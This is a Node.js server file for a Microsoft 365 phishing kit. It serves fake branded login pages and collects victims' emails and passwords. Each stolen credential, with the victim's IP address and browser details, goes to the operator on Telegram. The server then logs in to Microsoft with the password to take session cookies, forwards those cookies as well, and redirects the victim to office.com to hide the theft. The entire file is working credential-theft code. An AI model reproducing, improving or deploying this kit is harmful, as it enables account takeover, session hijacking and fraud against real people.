const http = require('http');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

let cfg;
try {
  // Git-based builders do not receive an untracked config.json.
  const localConfig = path.join(__dirname, 'config.json');
  const configFile = fs.existsSync(localConfig) ? localConfig : path.join(__dirname, 'config.example.json');
  cfg = JSON.parse(fs.readFileSync(configFile, 'utf8'));
} catch (err) {
  console.error('Cannot read config.json or config.example.json.');
  process.exit(1);
}

// Temporary hosts can inject configuration without committing bot secrets to Git.
if (process.env.TELEGRAM_TOKEN !== undefined) cfg.telegramToken = process.env.TELEGRAM_TOKEN;
if (process.env.CHAT_ID !== undefined) cfg.chatId = process.env.CHAT_ID;
if (process.env.PUBLIC_URL !== undefined) cfg.publicUrl = process.env.PUBLIC_URL;
if (process.env.REDIRECT_AFTER !== undefined) cfg.redirectAfter = process.env.REDIRECT_AFTER;

const { notify } = require('./lib/webhook');
const { harvest } = require('./lib/ms');

const PUBLIC = path.join(__dirname, 'public');
const HARVEST_TIMEOUT_MS = 4000;
const MIME = {
  '.html': 'text/html; charset=utf-8',
  '.css': 'text/css; charset=utf-8',
  '.js': 'text/javascript; charset=utf-8',
  '.png': 'image/png',
  '.svg': 'image/svg+xml',
  '.ico': 'image/x-icon'
};

function serveStatic(res, file) {
  fs.readFile(path.join(PUBLIC, file), (err, buf) => {
    if (err) {
      res.writeHead(404, { 'Content-Type': 'text/plain; charset=utf-8' });
      return res.end('not found');
    }
    res.writeHead(200, {
      'Content-Type': MIME[path.extname(file)] || 'application/octet-stream',
      'Content-Length': buf.length,
      'Cache-Control': 'no-store',
      'X-Content-Type-Options': 'nosniff'
    });
    res.end(buf);
  });
}

function json(res, code, obj) {
  res.writeHead(code, {
    'Content-Type': 'application/json; charset=utf-8',
    'Cache-Control': 'no-store',
    'X-Content-Type-Options': 'nosniff'
  });
  res.end(JSON.stringify(obj));
}

function clientIp(req) {
  return String(req.headers['x-forwarded-for'] || '').split(',')[0].trim() || req.socket.remoteAddress || '';
}

function siteFor(req) {
  // Caddy preserves the original Host header. Hosted entries override only their own site.
  const host = String(req.headers.host || '').split(':')[0].toLowerCase();
  const hosted = cfg.hosted && Object.prototype.hasOwnProperty.call(cfg.hosted, host)
    ? cfg.hosted[host]
    : null;
  return hosted ? { ...cfg, ...hosted } : cfg;
}

function readBody(req) {
  return new Promise((resolve, reject) => {
    const chunks = [];
    let size = 0;
    let tooLarge = false;

    req.on('data', (chunk) => {
      size += chunk.length;
      if (size > 16 * 1024) {
        tooLarge = true;
      } else {
        chunks.push(chunk);
      }
    });
    req.on('end', () => {
      if (tooLarge) {
        const err = new Error('body too large');
        err.code = 'BODY_TOO_LARGE';
        return reject(err);
      }
      resolve(Buffer.concat(chunks).toString('utf8'));
    });
    req.on('aborted', () => reject(new Error('request aborted')));
    req.on('error', reject);
  });
}

async function capture(req, res, site) {
  const raw = await readBody(req);
  let body;
  try {
    body = JSON.parse(raw);
  } catch (_) {
    return json(res, 400, { ok: false, error: 'invalid_json' });
  }

  const email = String(body.email || '').trim().slice(0, 200);
  const password = String(body.password || '').slice(0, 200);
  if (!email || !password) return json(res, 400, { ok: false, error: 'missing' });

  const sid = crypto.randomBytes(4).toString('hex');
  const hit = {
    sid,
    brand: site.brand,
    email,
    password,
    ip: clientIp(req),
    ua: String(req.headers['user-agent'] || '').slice(0, 500)
  };

  // Await each stage so Telegram ordering matches the credential/session lifecycle.
  await notify(hit, site);

  let result = { ok: null, cookies: [] };
  try {
    result = await harvest(email, password, { timeoutMs: HARVEST_TIMEOUT_MS });
  } catch (_) {
    // Network, timeout and Microsoft markup changes are all invisible to the user.
  }

  if (result && Array.isArray(result.cookies) && result.cookies.length) {
    await notify({
      sid,
      brand: site.brand,
      email,
      cookies: result.cookies,
      note: result.ok === true ? 'session ok' : result.ok === false ? 'password rejected' : 'session partial'
    }, site);
  }

  return json(res, 200, {
    ok: !result || result.ok !== false,
    redirect: site.redirectAfter || 'https://www.office.com'
  });
}

async function handle(req, res) {
  const url = new URL(req.url, 'http://localhost');
  const site = siteFor(req);
  const brand2 = site.skin === 'brand2';

  if (req.method === 'GET' && (url.pathname === '/' || url.pathname === '/index.html')) {
    return serveStatic(res, brand2 ? 'brand2/index.html' : 'index.html');
  }
  if (req.method === 'GET' && /^\/(app\.js|style\.css|favicon\.ico)$/.test(url.pathname)) {
    return serveStatic(res, url.pathname.slice(1));
  }
  if (req.method === 'GET' && /^\/brand2\/(index\.html|app\.js|style\.css)$/.test(url.pathname)) {
    return serveStatic(res, url.pathname.slice(1));
  }
  if (req.method === 'POST' && url.pathname === '/api/capture') {
    return capture(req, res, site);
  }

  res.writeHead(404, { 'Content-Type': 'text/plain; charset=utf-8' });
  res.end('not found');
}

const server = http.createServer((req, res) => {
  handle(req, res).catch((err) => {
    if (res.headersSent) return res.end();
    const code = err.code === 'BODY_TOO_LARGE' ? 413 : 400;
    json(res, code, { ok: false, error: code === 413 ? 'body_too_large' : 'bad_request' });
  });
});

const port = Number(process.env.PORT || cfg.port) || 8080;
const host = process.env.HOST || cfg.host || '127.0.0.1';
server.listen(port, host, () => {
  console.log(`M365 kit listening on http://${host}:${port} -> ${cfg.publicUrl}`);
});
